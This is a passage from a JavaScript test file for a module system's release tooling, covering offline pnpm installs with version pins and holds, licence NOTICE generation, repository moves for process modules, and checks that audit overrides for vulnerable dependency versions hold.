  put(root, 'scripts/offline-pins.mjs', `const [command] = process.argv.slice(2);\nif (command === 'bound') console.log(${tries});\nelse process.exit(${pinExit});\n`);
  put(root, 'bin/corepack', '#!/bin/sh\necho "ERR_PNPM_NO_OFFLINE_TARBALL  Failed to resolve something-1.0.0 in package mirror"\nexit 1\n');
  fs.chmodSync(path.join(root, 'bin/corepack'), 0o755);
  put(root, 'engine/pnpm-lock.yaml', '');
  put(root, 'repo/modules/.keep', '');
  put(root, 'scratch/.keep', '');
  put(root, 'pins.json', '[1, 2, 3]');
  return spawnSync(path.join(root, 'scripts/offline-install.sh'), [path.join(root, 'repo'), path.join(root, 'engine'), path.join(root, 'pins.json'), path.join(root, 'scratch')], { encoding: 'utf8', env: { ...process.env, PATH: `${path.join(root, 'bin')}:${process.env.PATH}` } });
}

test('the offline install is not stopped after a fixed number of tries: when the tries its bound gives run out while it is still pinning, it exits 1 and names the tries and the pins made', () => {
  const script = fs.readFileSync(path.join(here, 'offline-install.sh'), 'utf8');
  assert.doesNotMatch(script, /seq 1 40\b/);
  const ran = offlineInstall({ tries: 4, pinExit: 0 });
  assert.equal(ran.status, 1, ran.stdout + ran.stderr);
  assert.match(ran.stderr, /Expected the offline install to finish within 4 tries; it was still pinning one package for each try when they ran out \(3 pins made, listed in .*pins\.json\)\./);
  assert.equal(ran.stdout.match(/ERR_PNPM_NO_OFFLINE_TARBALL/g).length, 4, 'one install for each of the four tries, and no fifth');
});

test('the offline install, when pnpm fails for a reason no pin can mend (the pin step finds no missing package), exits 1 with what pnpm could not find and no claim about the tries', () => {
  const ran = offlineInstall({ tries: 9, pinExit: 3 });
  assert.equal(ran.status, 1, ran.stdout + ran.stderr);
  assert.match(ran.stderr, /The offline install failed\. What pnpm could not find on this machine:\nERR_PNPM_NO_OFFLINE_TARBALL/);
  assert.doesNotMatch(ran.stderr, /still pinning/);
  assert.equal(ran.stdout.match(/ERR_PNPM_NO_OFFLINE_TARBALL/g).length, 1);
});

test('the offline install stops at a refusal of the pin step, with that step\'s exit', () => {
  const ran = offlineInstall({ tries: 9, pinExit: 1 });
  assert.equal(ran.status, 1, ran.stdout + ran.stderr);
  assert.equal(ran.stdout.match(/ERR_PNPM_NO_OFFLINE_TARBALL/g).length, 1, 'no second try after a refusal');
});

test('against-local-engine.sh runs the install through offline-install.sh, then writes the pins by name and checks the audit overrides, in that order', () => {
  const script = fs.readFileSync(path.join(here, 'against-local-engine.sh'), 'utf8');
  const at = (text) => script.indexOf(text);
  assert.ok(at('scripts/offline-install.sh') > 0 && at('offline-pins.mjs" list') > at('scripts/offline-install.sh') && at('audit-overrides.mjs" check') > at('offline-pins.mjs" list'), 'install, then the pins file, then the audit check');
  assert.match(script, /audit-overrides\.mjs" check --overrides "\$engine\/package\.json" --lock "\$scratch\/repo\/pnpm-lock\.yaml"/);
  assert.match(script, /proof-line\.mjs" .*--pins-file "\$pins_file"/);
});

// ---- the offline proof holds the fixtures equal to the template ----------------

function offlineProofOnTemplate(changed) {
  const engine = scratch();
  const fixtureFolder = 'scripts/module-export/fixtures/release-template';
  const template = scratch();
  for (const file of ['check.yml', 'publish.yml']) {
    put(engine, `${fixtureFolder}/${file}`, fs.readFileSync(path.join(here, 'fixtures/release-template', file)));
    put(template, `.github/workflows/${file}`, changed === file ? `${fs.readFileSync(path.join(here, 'fixtures/release-template', file), 'utf8')}#` : fs.readFileSync(path.join(here, 'fixtures/release-template', file)));
  }
  return spawnSync('bash', [path.join(here, 'against-local-engine.sh'), engine, path.join(scratch(), 'tarballs')], { encoding: 'utf8', env: { ...process.env, LF_PROGRAMS: '/usr/bin/true', LF_MODULE_TEMPLATE: template } });
}

test('the offline proof stops, by file and before anything else, when the template\'s workflow differs from the fixtures by one byte, and says which is old', () => {
  for (const file of ['check.yml', 'publish.yml']) {
    const ran = offlineProofOnTemplate(file);
    assert.equal(ran.status, 2, ran.stdout + ran.stderr);
    assert.match(ran.stderr, new RegExp(`^${file.replace('.', '\\.')} differs between the fixtures \\(.*${file.replace('.', '\\.')}\\) and the template \\(.*${file.replace('.', '\\.')}\\): either the fixtures or the template copy is old`));
    assert.doesNotMatch(ran.stdout, /engine's packages to pack/, 'nothing ran before it');
  }
  const same = offlineProofOnTemplate(null);
  assert.match(same.stdout, /the fixtures of the move's tests equal the template's check\.yml and publish\.yml/);
  assert.doesNotMatch(same.stderr, /differs between the fixtures/);
});

// ---- the offline proof's last line ------------------------------------------

test('the last line of the offline proof always carries the offline clause, before any skip, stand in or pin clause', async () => {
  const { lastLine } = await import('./proof-line.mjs');
  const bare = lastLine({ skips: [], standIns: [], pins: undefined, noLicence: [] });
  assert.match(bare, /^every step passed, offline against a local engine \(not run: npm staging, the other platforms' tools; stood in: /);
  assert.notEqual(bare, 'every step passed');
  const full = lastLine({ skips: ['a: x'], standIns: ['b: y'], pins: [{ kind: 'direct' }, { kind: 'held' }, { kind: 'held' }], noLicence: [] });
  assert.ok(full.indexOf('offline against a local engine') < full.indexOf(', but skipped: a: x.'), full);
  assert.match(full, / stood in for: b: y\. offline pins \(1 direct, 2 held\): each named in the log above, none written into the module\.$/);
  const named = lastLine({ skips: [], standIns: [], pins: [{ kind: 'held' }], pinsFile: '/out/offline-pins.txt', noLicence: [] });
  assert.match(named, /offline pins \(0 direct, 1 held\): each named in \/out\/offline-pins\.txt, none written into the module\.$/, 'the last line gives the path of the file that names each hold and pin');
});

test('offline-pins list: every hold and pin is written by name to a file, one line each', () => {
  const root = fs.realpathSync(scratch());
  const pins = [
    { kind: 'direct', name: 'a', scope: ['@x/m'], range: '^1', version: '1.2.0', missing: '1.9.0' },
    { kind: 'held', name: 'b', parent: 'p@2.0.0', range: '^3', version: '3.1.0', missing: '3.9.0' },
  ];
  put(root, 'pins.json', JSON.stringify(pins));
  const run = spawnSync(process.execPath, [path.join(here, 'offline-pins.mjs'), 'list', '--pins', path.join(root, 'pins.json'), '--out', path.join(root, 'offline-pins.txt')], { encoding: 'utf8' });
  assert.equal(run.status, 0, run.stderr);
  assert.deepEqual(fs.readFileSync(path.join(root, 'offline-pins.txt'), 'utf8').split('\n').filter(Boolean), pins.map(pinSaid));
  assert.match(run.stdout, /2 holds and pins, each by name, in .*offline-pins\.txt/);
  fs.rmSync(path.join(root, 'pins.json'));
  assert.equal(spawnSync(process.execPath, [path.join(here, 'offline-pins.mjs'), 'list', '--pins', path.join(root, 'pins.json'), '--out', path.join(root, 'none.txt')], { encoding: 'utf8' }).status, 0, 'no pins is an empty file, not a failure');
  assert.equal(fs.readFileSync(path.join(root, 'none.txt'), 'utf8'), '');
});

test('a bundled package with no licence stated is counted and named in the last line; none adds nothing', async () => {
  const { lastLine, unlicensed } = await import('./proof-line.mjs');
  const notice = noticeText({ MIT: [{ name: 'zod', versions: ['4.6.7'] }], UNKNOWN: [{ name: 'odd', versions: ['1.0.0'] }, { name: '@s/no', versions: ['2.0.0', '2.1.0'] }] });
  assert.deepEqual(unlicensed(notice), ['@s/no@2.0.0', '@s/no@2.1.0', 'odd@1.0.0']);
  const line = lastLine({ skips: [], standIns: [], pins: undefined, noLicence: unlicensed(notice) });
  assert.match(line, /, but 3 bundled packages with no licence stated: @s\/no@2\.0\.0, @s\/no@2\.1\.0, odd@1\.0\.0\.$/);
  assert.equal(lastLine({ skips: [], standIns: [], pins: undefined, noLicence: unlicensed(noticeText({ MIT: [{ name: 'zod', versions: ['4.6.7'] }] })) }), lastLine({ skips: [], standIns: [], pins: undefined, noLicence: [] }));
  assert.doesNotMatch(lastLine({ skips: [], standIns: [], pins: undefined, noLicence: [] }), /licence/);
});

test('against-local-engine.sh says of the list what is true now: made from the offline install\'s lock, and the gate against the real registry was not run; it does not say npm did not make it', () => {
  const script = fs.readFileSync(path.join(here, 'against-local-engine.sh'), 'utf8');
  const line = script.split('\n').find((each) => each.includes('stood_in "$module: npm-shrinkwrap.json'));
  assert.ok(line !== undefined, 'a clause about the list');
  assert.ok(!/npm did not make/.test(script), 'no release has npm make the list');
  assert.match(line, /made it from the offline install's pnpm-lock\.yaml \(with this proof's holds and pins, peers included\)/);
  assert.match(line, /the gate against the real registry \(scripts\/install-matches-shrinkwrap\.mjs, which installs the tarball the way listen-fire add does and compares it with the list\) was not run/);
  assert.ok(!/--npm/.test(line), 'the clause names no way npm makes the list');
});

test('against-local-engine.sh builds its last line with proof-line.mjs and prints no bare pass line', () => {
  const script = fs.readFileSync(path.join(here, 'against-local-engine.sh'), 'utf8');
  assert.match(script, /scripts\/proof-line\.mjs/);
  assert.doesNotMatch(script, /step "every step passed"/);
});

// ---- NOTICE lists what the bundler read, not what package.json declares ------

test('NOTICE: the files a bundle names are the paths the bundler writes above each file\'s code', () => {
  const bundle = '// host-interface:wasi:clocks/monotonic-clock@0.3.0\nvar a = 1;\n// ../../node_modules/.pnpm/zod@4.6.7/node_modules/zod/v4/core.js\n@__NO_SIDE_EFFECTS__\n// component.ts\nvar b = 2; // a comment in code\n';
  assert.deepEqual(bundledFiles(bundle), ['../../node_modules/.pnpm/zod@4.6.7/node_modules/zod/v4/core.js', 'component.ts']);
});

test('NOTICE: a file is the module\'s own, or belongs to the package under node_modules whose package.json names its licence; any other is refused', () => {
  const root = fs.realpathSync(scratch());
  put(root, 'node_modules/.pnpm/zod@4.6.7/node_modules/zod/package.json', JSON.stringify({ name: 'zod', version: '4.6.7', license: 'MIT' }));
  put(root, 'node_modules/.pnpm/@scope+a@1.0.0/node_modules/@scope/a/package.json', JSON.stringify({ name: '@scope/a', version: '1.0.0', licenses: [{ type: 'ISC' }] }));
  put(root, 'modules/foo/component.ts', '');
  const folder = path.join(root, 'modules/foo');
  assert.deepEqual(packagesOf(['component.ts', 'host-interface:wasi:x', '../../node_modules/.pnpm/zod@4.6.7/node_modules/zod/v4/a.js', '../../node_modules/.pnpm/zod@4.6.7/node_modules/zod/v4/b.js', '../../node_modules/.pnpm/@scope+a@1.0.0/node_modules/@scope/a/dist/i.js'], folder), {
    MIT: [{ name: 'zod', versions: ['4.6.7'] }],
    ISC: [{ name: '@scope/a', versions: ['1.0.0'] }],
  });
  assert.throws(() => packagesOf(['../../packages/kit/define.ts'], folder), /found \.\.\/\.\.\/packages\/kit\/define\.ts/);
});

test('NOTICE: a module whose component bundles a package lists it, though package.json declares it only as a development dependency', () => {
  const root = fs.realpathSync(scratch());
  const kit = path.join(root, 'modules/foo/node_modules/@listen-fire/module-kit');
  fs.mkdirSync(path.dirname(kit), { recursive: true });
  fs.symlinkSync(path.resolve(here, '../../packages/module-kit'), kit);
  put(root, 'modules/foo/package.json', JSON.stringify({ name: '@lf/foo-module', devDependencies: { 'bundled-thing': '1.0.0' } }));
  put(root, 'modules/foo/component.ts', "import { thing } from 'bundled-thing';\nexport const a = thing;\n");
  put(root, 'modules/foo/node_modules/bundled-thing/package.json', JSON.stringify({ name: 'bundled-thing', version: '1.0.0', license: 'BSD-3-Clause', main: 'index.js' }));
  put(root, 'modules/foo/node_modules/bundled-thing/index.js', 'exports.thing = 1;\n');
  return readLicenses(path.join(root, 'modules/foo')).then((licences) => {
    assert.deepEqual(licences, { 'BSD-3-Clause': [{ name: 'bundled-thing', versions: ['1.0.0'] }] });
  });
});

// ---- a dependency of a dependency is held only to a version the lock file gives the same parent ------------------------------

const PARENT_LOCK = `lockfileVersion: '9.0'

packages:

  qs@6.14.2:
    resolution: {integrity: sha512-a}

  qs@6.16.1:
    resolution: {integrity: sha512-b}

snapshots:

  express@4.22.3:
    dependencies:
      qs: 6.14.2

  express@5.3.0:
    dependencies:
      accepts: 2.0.0
      qs: 6.16.1

  '@modelcontextprotocol/sdk@1.32.1(zod@4.6.7)':
    dependencies:
      express: 5.3.0
      jose: 6.2.13(foo@1.0.0)
`;
const heldFor = (missing, parentRange, lock = PARENT_LOCK) => decide({ missing, manifests: manifestsOf({ devDependencies: { '@modelcontextprotocol/sdk': '1.32.1' } }), lock: readLock(lock), parentDependencies: (name) => (parentRange === undefined ? undefined : { [missing.name]: parentRange, other: '^1' }), semver, existing: [] });

test('held: a dependency of a dependency is held to the version the lock gives that same parent, and only under that parent', () => {
  const pin = heldFor({ name: 'qs', version: '6.17.2', parent: { name: 'express', version: '5.3.0' } }, '^6.16.0');
  assert.deepEqual([pin.kind, pin.version, pin.parent, pin.range, overrideKeys(pin)], ['held', '6.16.1', 'express@5.3.0', '^6.16.0', ['express@5.3.0>qs']]);
  const jose = heldFor({ name: 'jose', version: '6.3.1', parent: { name: '@modelcontextprotocol/sdk', version: '1.32.1' } }, '^6.1.0');
  assert.deepEqual([jose.version, overrideKeys(jose)], ['6.2.13', ['@modelcontextprotocol/sdk@1.32.1>jose']]);
});

test('held: a version outside the range the parent declares is refused, naming the range and the version', () => {
  pinRefusal(() => heldFor({ name: 'qs', version: '6.17.2', parent: { name: 'express', version: '5.3.0' } }, '^6.17.0'), /give express@5\.3\.0 a qs in its declared range "\^6\.17\.0"; it gives 6\.16\.1/);
});

test('held: a parent the lock file does not hold, or a range that cannot be read, is refused by name', () => {
  pinRefusal(() => heldFor({ name: 'qs', version: '6.17.2', parent: { name: 'express', version: '5.9.0' } }, '^6.16.0'), /hold express@5\.9\.0 with a qs to hold qs to.*qs 6\.14\.2, 6\.16\.1, none of them under express@5\.9\.0/);
  pinRefusal(() => heldFor({ name: 'qs', version: '6.17.2', parent: { name: 'express', version: '5.3.0' } }, undefined), /read the range express@5\.3\.0 declares for qs/);
});

test('held: the lock file\'s snapshots are read by parent, dependencies with their peer suffix stripped', () => {
  const lock = readLock(PARENT_LOCK);
  assert.deepEqual([...lock.dependenciesOf.get('express@4.22.3').get('qs')], ['6.14.2']);
  assert.deepEqual([...lock.dependenciesOf.get('@modelcontextprotocol/sdk@1.32.1').get('jose')], ['6.2.13']);
});

// ---- a process module: an npm package listen-fire starts, from its lf-external.yaml ----

const PROCESS_PACKAGE = {
  name: '@listen-fire/procy',
  license: 'Apache-2.0',
  version: '0.12.8',
  scripts: {
    'code:type-check': 'tsc --pretty --noEmit && node ../../scripts/check-module-boundary.cjs',
    test: 'jest --config jest.config.cjs',
    prepack: 'node ../../scripts/build-packages.cjs .',
    postpack: 'node ../../scripts/build-packages.cjs --restore .',
  },
  main: 'index.ts',
  bin: { 'lf-procy': './dist/serve.js' },
  dependencies: { '@listen-fire/module-runtime': 'workspace:^', '@listen-fire/model-providers': 'workspace:^', zod: '4.6.7' },
  peerDependencies: { '@listen-fire/engine': '>=0.12.0 <1.0.0' },
  devDependencies: {
    '@listen-fire/engine': 'workspace:^',
    'module-runtime': 'workspace:@listen-fire/module-runtime@*',
    'model-providers': 'workspace:@listen-fire/model-providers@*',
    'movement-engine': 'workspace:@listen-fire/engine@*',
  },
  files: ['dist', 'lf-external.yaml', 'lf-external.ocr.yaml'],
  publishConfig: { access: 'public', main: './dist/index.js', bin: { 'lf-procy': './dist/serve.js' } },
};
const PROCESS_ENTRY_YAML = '# put this file in <project>/externals/procy/\nname: procy\nkind: core\nslot: models\ncommand: [node, node_modules/@listen-fire/procy/dist/serve.js]\nsettings:\n  - { name: vendor, label: who answers }\n';

function makeProcessCheckout() {
  const fixture = makeMainCheckout();
  put(fixture.main, 'packages/module-runtime/package.json', JSON.stringify({ name: '@listen-fire/module-runtime', version: '0.12.9' }));
  put(fixture.main, 'packages/model-providers/package.json', JSON.stringify({ name: '@listen-fire/model-providers', version: '0.12.7' }));
  put(fixture.main, 'modules/procy/package.json', `${JSON.stringify(PROCESS_PACKAGE, null, 2)}\n`);
  put(fixture.main, 'modules/procy/lf-external.yaml', PROCESS_ENTRY_YAML);
  put(fixture.main, 'modules/procy/lf-external.ocr.yaml', PROCESS_ENTRY_YAML.replace('name: procy', 'name: procy_ocr').replace('slot: models', 'slot: ocr'));
  put(fixture.main, 'modules/procy/serve.ts', "import { serveSlot } from 'module-runtime/module-wire';\nimport { chat } from 'model-providers/chat';\nimport { logger } from 'movement-engine/public/log';\nexport const a = [serveSlot, chat, logger];\n");
  put(fixture.main, 'modules/procy/index.ts', "export * from './serve';\n");
  put(fixture.main, 'modules/procy/jest.config.cjs', "module.exports = require('../../jest.config.base.cjs')(__dirname);\n");
  put(fixture.main, 'modules/procy/__test__/serve.unit.test.ts', "import { a } from '../serve';\n");
  put(fixture.main, 'modules/procy/README.md', '# procy\n');
  put(fixture.main, 'modules/procy/CHANGELOG.md', '# procy\n');
  git(fixture.main, 'add', '.');
  git(fixture.main, 'commit', '--quiet', '-m', 'a process module');
  return { ...fixture, head: git(fixture.main, 'rev-parse', 'HEAD').trim() };
}
const PROCY_REACHES = { procy: { reaches: ['api.procy.example'], reason: 'its source fixes api.procy.example.' } };
const PROCY_LISTED = { procy: { listed: { models: '@lf/procy-models', ocr: '@lf/procy-ocr' }, holdsKey: false } };
const moveProcess = (fixture, extra = {}, log = quiet) => {
  const target = path.join(scratch(), 'procy');
  moveModule({ module: 'procy', from: fixture.main, ref: fixture.head, target, template: makeTemplate(), release: '0.18.0', nodeReaches: PROCY_REACHES, listNames: PROCY_LISTED, ...extra }, log);
  return target;
};

test('a process module (no lf block, an lf-external yaml beside its package.json) is written as a repository of its own', () => {
  const fixture = makeProcessCheckout();
  const said = [];
  const target = moveProcess(fixture, {}, (line) => said.push(line));
  const files = filesOf(target);
  for (const file of ['modules/procy/lf-external.yaml', 'modules/procy/lf-external.ocr.yaml', 'modules/procy/serve.ts', 'modules/procy/__test__/serve.unit.test.ts', 'modules/procy/tsconfig.build.json', 'modules/procy/README.md', '.github/workflows/check.yml', '.github/workflows/publish.yml', 'README.md', 'CONTRIBUTING.md']) {
    assert.ok(files.includes(file), `${file} is written`);
  }
  assert.equal(
    fs.readFileSync(path.join(target, 'modules/procy/serve.ts'), 'utf8'),
    "import { serveSlot } from '@listen-fire/module-runtime/module-wire';\nimport { chat } from '@listen-fire/model-providers/chat';\nimport { logger } from '@listen-fire/engine/public/log';\nexport const a = [serveSlot, chat, logger];\n",
  );
  const pkg = JSON.parse(fs.readFileSync(path.join(target, 'modules/procy/package.json'), 'utf8'));
  assert.ok(!('lf' in pkg) && !('publishTo' in pkg) && pkg.private !== true);
  assert.deepEqual(pkg.publishConfig, PROCESS_PACKAGE.publishConfig, 'its own publishConfig, which names its bin, is kept');
  assert.deepEqual(pkg.files, [...PROCESS_PACKAGE.files, 'npm-shrinkwrap.json'], 'npm does not publish the shrinkwrap unless it is named');
  assert.equal(pkg.scripts['build:npm'], 'node ../../scripts/build-npm-package.mjs .');
  const readme = fs.readFileSync(path.join(target, 'README.md'), 'utf8');
  assert.match(readme, /^listen-fire add models=@lf\/procy-models$/m);
  assert.match(readme, /^listen-fire add ocr=@lf\/procy-ocr$/m);
  assert.ok(!/externals\//.test(readme), 'a module on the list is not installed by hand');
  assert.match(readme, /@listen-fire\/procy/);
  assert.match(readme, /`npm-shrinkwrap\.json`, which pins every package it needs, peers included, at the versions the module's own tests ran on\. When it is installed from the modules list, exactly that list is installed, less any optional or platform package npm leaves out on that machine\. When you install it with `npm install` yourself, its peers come at whatever version npm picks that day\./);
  assert.ok(!/\{\{/.test(readme), readme);
  assert.ok(!/\{\{/.test(fs.readFileSync(path.join(target, 'CONTRIBUTING.md'), 'utf8')));
  assert.ok(said.some((line) => /process module/.test(line) && /component/.test(line) && /registry/.test(line) && /modules list/.test(line) && /modules test/.test(line)), said.join('\n'));
});

test('the package file of a process module\'s repository has no workspace: reference and no path that leaves the folder', () => {
  const target = moveProcess(makeProcessCheckout());
  const text = fs.readFileSync(path.join(target, 'modules/procy/package.json'), 'utf8');
  assert.ok(!text.includes('workspace:'), text);
  assert.ok(!/(?<![\w.])\.\.\//.test(text.replace('"build:npm": "node ../../scripts/build-npm-package.mjs ."', '')), text);
  const pkg = JSON.parse(text);
  assert.deepEqual(pkg.dependencies, { '@listen-fire/module-runtime': '^0.12.9', '@listen-fire/model-providers': '^0.12.7', zod: '4.6.7' });
  assert.deepEqual(pkg.devDependencies, { '@listen-fire/engine': '^0.18.0' });
  assert.ok(!('prepack' in pkg.scripts) && !('postpack' in pkg.scripts));
  assert.equal(pkg.scripts['code:type-check'], 'tsc --pretty --noEmit');
  assert.ok(fs.existsSync(path.join(target, 'scripts/build-npm-package.mjs')), 'the one path above the folder names a file the repository has');
});

test('the release workflow of a process module\'s repository publishes the npm package and nothing else', () => {
  const workflow = fs.readFileSync(path.join(moveProcess(makeProcessCheckout()), '.github/workflows/publish.yml'), 'utf8');
  assert.match(workflow, /scripts\/check-module\.sh "\$FOLDER"/);
  assert.match(workflow, /scripts\/publish-module\.sh --checked --gate-passed "\$GATE_SHA512" "\$FOLDER"/);
  assert.match(workflow, /id-token: write/);
  assert.ok(!/packages: write|LF_REGISTRY_TOKEN|component|ghcr/.test(workflow), workflow);
});

test('a process module is refused a --publish-to, since it publishes to npm only', () => {
  refusal(() => moveProcess(makeProcessCheckout(), { 'publish-to': 'ghcr.io/x/procy' }), /procy is a process module.*npm package and nothing else.*--publish-to/s);
});

test('a folder with neither an lf block nor an lf-external yaml beside its package.json is still refused', () => {
  const fixture = makeMainCheckout();
  refusal(() => moveModule(options(fixture, makeTemplate(), path.join(scratch(), 'o'), { module: 'bar' }), quiet), /no "lf" block and no lf-external\.yaml beside it/);
});

test('read-module kind: an adapter, a role module, a process module; a folder of neither kind is refused', () => {
  assert.equal(readModule(rootWithModule('foo', { name: '@listen-fire/foo', lf: { name: '@lf/foo' } }), 'foo', 'kind').stdout, 'adapter\n');
  assert.equal(readModule(rootWithModule('foo', { name: '@lf/foo-module', private: true, lf: { name: '@lf/foo', role: 'files' } }), 'foo', 'kind').stdout, 'role\n');
  const process = rootWithModule('foo', { name: '@listen-fire/foo' });
  put(process, 'modules/foo/lf-external.yaml', 'name: foo\n');
  assert.equal(readModule(process, 'foo', 'kind').stdout, 'process\n');
  assert.equal(readModule(process, 'foo', 'npm-package').stdout, 'true\n');
  const neither = readModule(rootWithModule('foo', { name: '@listen-fire/foo' }), 'foo', 'kind');
  assert.equal(neither.status, 1);
  assert.match(neither.stderr, /no "lf" block and no lf-external\.yaml beside it/);
});

test('check-module: a process module skips NOTICE, the component, the publish dry run and the kit run, by name, and records its tarball', () => {
  const root = checkModuleRoot({ scripts: SCRIPTS });
  const { lf: _lf, publishTo: _publishTo, ...manifest } = JSON.parse(fs.readFileSync(path.join(root, 'modules/foo/package.json'), 'utf8'));
  put(root, 'modules/foo/package.json', JSON.stringify(manifest));
  put(root, 'modules/foo/lf-external.yaml', 'name: foo\n');
  fs.rmSync(path.join(root, 'modules/foo/dist'), { recursive: true });
  // The pack: a tarball of a few bytes in the folder it is given, its path printed, as pack-module.mjs prints it.
  // The list is made before the pack, from the repository's own lock file (the tree the tests above ran on), and is gone from the folder when the check ends.
  put(root, 'scripts/make-shrinkwrap.mjs', "import fs from 'node:fs';\nfs.writeFileSync(`${process.argv[2]}/npm-shrinkwrap.json`, '{}');\nfs.writeFileSync(new URL('../shrinkwrap-ran.txt', import.meta.url), process.argv.slice(2).join(' '));\n");
  put(root, 'scripts/pack-module.mjs', "import fs from 'node:fs';\nif (!fs.existsSync(`${process.argv[2]}/npm-shrinkwrap.json`)) { console.error('no shrinkwrap in the folder when it is packed'); process.exit(1); }\nfs.mkdirSync(process.argv[3], { recursive: true });\nfs.writeFileSync(`${process.argv[3]}/foo-1.0.0.tgz`, 'tarball');\nconsole.log(`${process.argv[3]}/foo-1.0.0.tgz`);\n");
  const result = checkModule(root);
  assert.equal(result.status, 0, result.stdout + result.stderr);
  assert.equal(fs.readFileSync(path.join(root, 'shrinkwrap-ran.txt'), 'utf8'), `${root}/modules/foo --lock ${root}/pnpm-lock.yaml`, 'a release publishes the list made from the lock file its tests ran on, not one npm picks that day');
  assert.ok(!fs.existsSync(path.join(root, 'modules/foo/npm-shrinkwrap.json')), 'the folder is as it was when the check ends');
  assert.deepEqual(fs.readFileSync(path.join(root, '.checked/foo.skipped'), 'utf8').split('\n').filter(Boolean), [
    'NOTICE (a process module has no component, so it bundles no package: npm installs its dependencies)',
    'the component build (a process module has no component: listen-fire starts it from its lf-external.yaml)',
    'the publish dry run (modules publish --dry-run; a process module publishes to no registry)',
    'the kit run (modules test; it does not test a process module)',
  ]);
  const [line, ...rest] = fs.readFileSync(path.join(root, '.checked/foo.sha256'), 'utf8').split('\n').filter(Boolean);
  assert.match(line, /^sha256:[0-9a-f]{64} {2}\.checked\/foo\.tgz$/);
  assert.deepEqual(rest, []);
  const offline = checkModule(root, { LF_OFFLINE_PROOF: '1' });
  assert.equal(offline.status, 0, offline.stdout + offline.stderr);
  assert.equal(fs.readFileSync(path.join(root, 'shrinkwrap-ran.txt'), 'utf8'), `${root}/modules/foo --lock ${root}/pnpm-lock.yaml`, 'the offline proof makes it the same way');
  assert.ok(!/make-shrinkwrap\.mjs"[^\n]*--npm/.test(fs.readFileSync(path.join(root, 'scripts/check-module.sh'), 'utf8')), 'the check never has npm make the list');
});

// ---- the audit overrides are checked against what the install put there ------

const FXP = 'fast-xml-parser@>=4.0.0 <4.5.5';
const lockWith = (...snapshots) => `lockfileVersion: '9.0'\n\nsnapshots:\n\n${snapshots.join('\n\n')}\n`;
const heldLock = (...versions) => lockWith(...versions.map((version, at) => `  parentpkg@2.0.0(peer@${at}):\n    dependencies:\n      fast-xml-parser: ${version}`), ...versions.map((version) => `  fast-xml-parser@${version}: {}`));
const auditHeld = (lock, audit, range = '^4.0.0') => decide({ missing: { name: 'fast-xml-parser', version: '4.5.7', parent: { name: 'parentpkg', version: '2.0.0' } }, manifests: manifestsOf({}), lock: readLock(lock), parentDependencies: () => ({ 'fast-xml-parser': range }), semver, existing: [], audit });

test('audit: a hold older than an override\'s version is refused by name, with the hold, the override and what the lock holds', () => {
  pinRefusal(() => auditHeld(heldLock('4.4.1'), [{ key: FXP, value: '^4.5.5' }]), /parentpkg@2\.0\.0.*audit override "fast-xml-parser@>=4\.0\.0 <4\.5\.5": "\^4\.5\.5".*gives 4\.4\.1/s);
});

test('audit: where a hold and an override disagree and the lock holds a version inside both, the override wins and the pin says so', () => {
  const pin = auditHeld(heldLock('4.5.0', '4.5.9'), [{ key: 'fast-xml-parser@>=4.0.0', value: '>=4.5.0 <4.5.5' }]);
  assert.equal(pin.version, '4.5.0', 'the highest version inside the parent\'s range that the override allows');
  assert.deepEqual(pin.overrideWon, { key: 'fast-xml-parser@>=4.0.0', value: '>=4.5.0 <4.5.5', instead: '4.5.9' });
  assert.match(pinSaid(pin), /held to 4\.5\.0.*the audit override "fast-xml-parser@>=4\.0\.0": ">=4\.5\.0 <4\.5\.5" wins over 4\.5\.9/);
});

test('audit: a hold that no override names is made as before, with no mention of one', () => {
  const pin = auditHeld(heldLock('4.4.1'), [{ key: 'unrelated@<1', value: '^1' }]);
  assert.equal(pin.version, '4.4.1');
  assert.equal(pin.overrideWon, undefined);
  assert.ok(!/audit override/.test(pinSaid(pin)));
});

test('audit: a direct pin that breaks an override is refused by name too', () => {
  const lock = readLock(lockWith('  tldts-core@6.1.44: {}', '  tldts-core@7.0.1: {}'));
  assert.throws(
    () => decide({ missing: { name: 'tldts-core', version: '7.4.0' }, manifests: manifestsOf({ dependencies: { 'tldts-core': '^7.0.0' } }), lock, parentDependencies: () => undefined, semver, existing: [], audit: [{ key: 'tldts-core@<7.0.5', value: '^7.0.5' }] }),
    (error) => error instanceof PinRefusal && /audit override "tldts-core@<7\.0\.5": "\^7\.0\.5" allows; it gives 7\.0\.1/.test(error.message),
  );
});

const installedLock = (...versions) => lockWith(...versions.map(([name, version]) => `  ${name}@${version}: {}`));
const AUDIT_LIST = [{ key: FXP, value: '^4.5.5' }, { key: 'hono@>=4.0.0 <4.12.25', value: '^4.12.25' }, { key: 'plain', value: '^2.0.0' }, { key: 'under>child@<2', value: '^2.1.0' }];

test('audit check: a tree in which every package an override names is inside it passes, and each override says what it was checked against', () => {
  const { lines, broken } = auditCheck({ lock: installedLock(['fast-xml-parser', '4.5.7'], ['fast-xml-parser', '5.0.1'], ['hono', '4.12.30']), overrides: AUDIT_LIST, semver });
  assert.deepEqual(broken, []);
  assert.ok(lines.includes('audit override "fast-xml-parser@>=4.0.0 <4.5.5": "^4.5.5": fast-xml-parser installed as 4.5.7, 5.0.1, all inside it'), lines.join('\n'));
  assert.ok(lines.includes('audit override "plain": "^2.0.0": no package named plain is installed'));
});

test('audit check: a package the install holds older than the override fails by name, with the installed version and the override', () => {
  const { broken } = auditCheck({ lock: installedLock(['fast-xml-parser', '4.4.1']), overrides: AUDIT_LIST, semver });
  assert.equal(broken.length, 1);
  assert.match(brokenText(broken[0]), /^fast-xml-parser 4\.4\.1 is installed, and the audit override "fast-xml-parser@>=4\.0\.0 <4\.5\.5": "\^4\.5\.5" names it; no hold or pin of the offline proof put it there/);
});

test('audit check: a hold or a pin of the offline proof that put the unpatched version there is named', () => {
  const pins = [{ kind: 'held', name: 'fast-xml-parser', parent: 'parentpkg@2.0.0', version: '4.4.1', missing: '4.5.7', range: '^4' }];
  const held = auditCheck({ lock: installedLock(['fast-xml-parser', '4.4.1']), overrides: AUDIT_LIST, semver, pins }).broken[0];
  assert.match(brokenText(held), /a hold of the offline proof put it there \(held under parentpkg@2\.0\.0; pnpm wanted 4\.5\.7\)/);
  const direct = auditCheck({ lock: installedLock(['hono', '4.1.0']), overrides: AUDIT_LIST, semver, pins: [{ kind: 'direct', name: 'hono', version: '4.1.0', missing: '4.12.30', scope: ['@listen-fire/foo'] }] }).broken[0];
  assert.match(brokenText(direct), /a pin of the offline proof put it there \(pinned for @listen-fire\/foo; pnpm wanted 4\.12\.30\)/);
});

test('audit check: an override for a package that only the fresh install reaches, which the move did not copy, is caught', () => {
